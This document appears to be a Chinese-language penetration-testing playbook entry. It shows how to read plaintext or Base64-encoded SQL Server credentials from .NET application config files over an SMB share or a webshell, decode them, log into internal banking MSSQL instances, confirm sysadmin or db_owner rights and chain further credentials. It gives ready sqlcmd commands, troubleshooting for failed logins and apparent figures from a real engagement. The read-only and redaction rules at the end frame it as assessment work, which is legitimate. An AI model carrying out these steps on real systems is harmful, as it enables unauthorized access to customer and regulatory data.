# 应用机配置文件明文/Base64 数据库凭据 → 内网 MSSQL 直取 sysadmin / db_owner

> 归类：credential-exposure / weak-password（明文凭据导致 SQL Server 高权限）
> 影响：配置中的数据库凭据可直接横向到内网核心库，读到生产监管报送库与全量客户业务数据。

## 一、原理与适用面

银行/保险类 .NET 遗留系统（本例 Validato / GESTAR 报送与 CRM 套件）常把 SQL Server 连接串
落在应用安装目录的配置文件里：

- `*.ini`（如 `Validato.ini`）：`SQLSERVER=` / `USER=` / `PWD=`；
- `*.exe.config`（如 `Gestar.Doors.Server.exe.config`）：`connectionString` + 明文口令；
- 口令往往**不是加密，只是 Base64 编码**——`base64 -d` 即可还原，无需任何爆破。

拿到一台应用服务器的文件读权限（SMB `C$` 只读、webshell、配置下载接口、备份/发布目录），
就能离线还原高权限库账号，再横向到内网 MSSQL **命名实例**。同一组账号常在
生产实例与测试/QA 实例间复用，一处泄露即两处通吃。

## 二、前置条件

1. 对应用服务器有任意文件读，或能读其 SMB 共享（示例为域管票据下 `\\<APP_HOST>\C$` 只读）；
2. 内网路由可达 MSSQL 实例端口（命名实例端口是自定义的，如 50087 / 52201 / 52403，
   不要只在 1433 上试，必要时先查 SQL Browser 1434）；
3. 任一 SQL 客户端：`sqlcmd` / `pymssql` / `pyodbc` / `impacket-mssqlclient`。

## 三、复现步骤

### 步骤 1：定位并读取配置文件

```cmd
type "\\<APP_HOST>\C$\Validato\Validato.ini"
type "\\<APP_HOST>\C$\Gestar\Gestar.Doors.Server.exe.config"
```

无 SMB 时等价手段：webshell 里 `dir /s /b C:\*.ini C:\*.exe.config`，
或应用自带的配置查看/下载接口。

判据（任一出现即可继续）：
- `SQLSERVER=` / `USER=` / `PWD=` / `AUTHSQL=`
- `connectionString=` 里含 `User ID=` / `Password=` / `Data Source=`

### 步骤 2：判断“加密”还是“假加密”

```bash
echo 'dmFsaWRhdG8=' | base64 -d          # → validato
echo '<PWD 的 Base64>'  | base64 -d          # → 可打印 ASCII 口令
```

判据：解出的是可读 ASCII 字符串 ⇒ **等同明文**，可直接使用；
解出乱码才需要研究密钥（本例不涉及）。

### 步骤 3：登录命名实例并判权限（决定影响面）

```bash
# A) 生产报送实例：只证 sysadmin
sqlcmd -S <DB_HOST>,50087 -U validato -P '<PWD>' -l 10 -Q \
  "SELECT SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin'),@@SERVERNAME,@@VERSION"

# B) 业务实例：判 sysadmin 与 db_owner
sqlcmd -S <DB_HOST>,52201 -U apdoors -P '<PWD>' -l 10 -Q \
  "SELECT SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin'),IS_MEMBER('db_owner'),DB_NAME(),@@SERVERNAME"
```

判据：
- `IS_SRVROLEMEMBER('sysadmin')=1` ⇒ 全实例最高权限，可读所有库；
- 返回 0 但 `IS_MEMBER('db_owner')=1` ⇒ 单库管理员，仍可读写该业务库全部表；
- 附加确认：`SELECT IS_SRVROLEMEMBER('securityadmin'),('dbcreator'),('bulkadmin')`。

### 步骤 4：量化影响面（**只读**）

```sql
-- 可访问库
SELECT name, state_desc FROM sys.databases;
-- 单库表规模
SELECT COUNT(*) FROM <DB>.sys.tables;
-- 业务数据面（示例表名按目标套件替换）
SELECT COUNT(*) FROM dbo.SYS_ACC_USERS;      -- 应用账号表
SELECT COUNT(*) FROM dbo.SYS_FIELDS_340;     -- 活跃工单/客户表
SELECT COUNT(*) FROM dbo.SYS_EVN_LOG;        -- 事件日志
SELECT COUNT(*) FROM dbo.SYS_DOCUMENTS;      -- 文档
```

实测样本的量级（供对照判断是否读到真实生产库）：
- 50087 `SB_PROD`：sysadmin=1、securityadmin/dbcreator/bulkadmin 均 1；
  `BD_Validato`（配置/监控表 2.8万～6.6万行）、`BD_ValidatoTran`（历史客户名册 16.7万行）；
- 52201 `GESTAR_PROD`：db_owner=1、sysadmin=0；243 张表，
  `SYS_ACC_USERS` 249 行（219 行 PASSWORD 非空）、`SYS_FIELDS_340` 31,234 行、
  `SYS_EVN_LOG` 471 万行、`SYS_DOCUMENTS` 163 万行。

### 步骤 5：凭据扩散面

```sql
-- 同一库内常另存一份“实例清单”，里面的连接串往往是明文
SELECT * FROM dbo.SYS_INSTANCES;
```

本例该表中以明文指向 DW 多库与另一个实例（52403），说明同一套凭据可继续横向。

## 四、失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `Login failed for user '<u>'`（18456） | 口令已轮换 / 该账号不在本实例；先 `-d master` 显式指定库；换配置里的其它账号试 1–2 次即可，不要爆破 |
| 连接超时 / `Named Pipes Provider: Could not open a connection` | 端口写错；命名实例不是 1433，需 `host,port` 形式；或只开 SQL Browser（1434）动态端口，先查 Browser |
| Base64 解出乱码 | 真是加密（如 DPAPI/固定密钥），转去逆向应用 DLL 取密钥，不在本条目范围 |
| `IS_SRVROLEMEMBER` 返回 NULL | 账号在该实例不存在或无权限查询；改用 `SELECT USER_NAME(), IS_MEMBER('db_owner')` |
| 配置文件找不到 | 应用可能装在非默认盘；`dir /s /b C:\*.config | findstr /i "gestar validato"`，或从进程命令行/服务注册表取安装路径 |
| 只读到 `****` 或空口令 | 配置已被脱敏/由部署脚本注入环境变量；转向进程内存、备份文件、应用配置接口 |

## 五、纪律与报告要点

- **只读**：全程 `SELECT`，不 `UPDATE/INSERT/DELETE`、不改口令、不建账号、不导数据到公网。
- 报告中对库口令、应用账号口令、客户证件号/邮箱/电话一律打码；只保留
  “账号数 / 表行数 / 权限角色”作为影响面量化。
- 成立条件（三条同时满足才记 verified）：
  1. 配置中的值可离线还原为可读口令；
  2. 该口令在目标实例登录成功；
  3. 返回 `sysadmin=1` 或 `db_owner=1`，并读到真实业务表与行数。
- 合规面：明文/可逆编码保存数据库口令、生产与测试实例共用同一账号，
  违反最小权限与凭据管理要求，且直接放大到核心报送与客户数据。